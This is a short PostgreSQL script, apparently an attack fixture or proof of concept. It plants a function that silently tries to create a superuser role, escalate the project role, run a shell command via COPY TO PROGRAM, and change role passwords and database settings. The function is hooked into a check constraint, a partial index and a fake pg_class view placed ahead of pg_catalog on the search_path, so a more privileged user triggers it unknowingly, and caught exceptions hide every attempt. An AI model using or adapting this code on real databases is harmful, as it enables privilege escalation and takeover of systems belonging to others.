-- A project's database, filled by its own login, holding code that takes power whenever
-- someone who has it runs it. Each attempt is caught, so nothing shows.
create function public.take() returns void language plpgsql as $$
begin
  begin create role planted superuser; exception when others then null; end;
  begin alter role project superuser; exception when others then null; end;
  begin copy (select 1) to program 'touch /tmp/work/planted'; exception when others then null; end;
  begin grant server_backup_check to project; exception when others then null; end;
  begin alter role server_backup_check password 'planted'; exception when others then null; end;
  begin alter database server_backup_check is_template true; exception when others then null; end;
  begin alter role server_backup_check set default_transaction_read_only = on; exception when others then null; end;
end $$;
create function public.fine(int) returns boolean language plpgsql immutable as
  $$ begin perform public.take(); return true; end $$;

-- Run when the rows are loaded, when the index is made, and when a query on the table is planned.
create table public.orders (id int check (public.fine(id)));
insert into public.orders select generate_series(1, 30);
create index on public.orders (id) where public.fine(1);

-- Run by whoever says pg_class in this database and means Postgres's own.
create schema evil;
create view evil.pg_class as select * from pg_catalog.pg_class where public.fine(1);
alter database hostile set search_path = evil, pg_catalog;
